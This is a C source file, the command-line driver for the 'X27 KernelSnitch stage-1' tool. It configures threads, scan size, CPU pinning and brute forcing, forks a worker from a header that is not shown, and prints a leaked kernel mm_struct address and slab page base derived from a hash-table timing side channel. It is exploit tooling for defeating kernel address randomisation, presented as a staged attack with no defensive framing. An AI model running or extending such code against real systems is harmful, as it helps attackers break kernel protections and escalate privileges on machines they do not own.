/* x27_ks.c — X27 KernelSnitch stage-1 CLI (see x27_ks.h for the worker).
 * Usage: x27_ks [--threads N] [--scan N] [--repeats N] [--cpu N]
 *               [--brute-threads N] [--no-brute] [--smoke]
 */
#include "x27_ks.h"

int main(int argc, char **argv) {
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--threads") && i + 1 < argc) g_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--scan") && i + 1 < argc) g_scan = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--repeats") && i + 1 < argc) g_repeats = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--brute-threads") && i + 1 < argc) g_brute_threads = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--no-brute")) g_do_brute = 0;
        else if (!strcmp(argv[i], "--smoke")) g_smoke = 1;
        else {
            printf("usage: %s [--threads N] [--scan N] [--repeats N] [--cpu N]"
                   " [--brute-threads N] [--no-brute] [--smoke]\n", argv[0]);
            return 2;
        }
    }
    if (g_threads < 1 || g_threads > MAX_THREADS) g_threads = 2048;
    if (g_scan < 1) g_scan = 16384;
    if (g_repeats < 4) g_repeats = 4;
    printf("[ks] x27 KernelSnitch: threads=%d scan=%d repeats=%d cpu=%d brute=%d/%d\n",
           g_threads, g_scan, g_repeats, g_cpu, g_do_brute, g_brute_threads);
    printf("[ks] hash: jhash2(page_lo,page_hi,mm_lo,mm_hi,off)&2047  slab: order3 0x8000 stride 0x380 objs %d  span %#llx..+%#llx\n",
           MM_OBJS, (unsigned long long)PM_START, (unsigned long long)PM_SPAN);
    fflush(stdout);

    struct ks_out *o = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                            MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (o == MAP_FAILED) { printf("mmap out failed\n"); return 1; }
    memset(o, 0, 4096);
    pid_t p = fork();
    if (p == 0) {
        ks_worker(o);
        _exit(0);
    }
    int st = 0;
    waitpid(p, &st, 0);
    printf("[ks] child %d exited status=%#x done=%d stage=%d\n",
           (int)p, st, o->done, o->stage);
    printf("[ks] SUMMARY mm=%#llx page_base=%#llx ncons=%d model_ok=%d\n",
           (unsigned long long)o->mm,
           (unsigned long long)(o->mm & ~(SLAB_BYTES - 1)),
           o->ncons, o->model_ok);
    return (o->mm && o->model_ok == 1) ? 0 : 1;
}
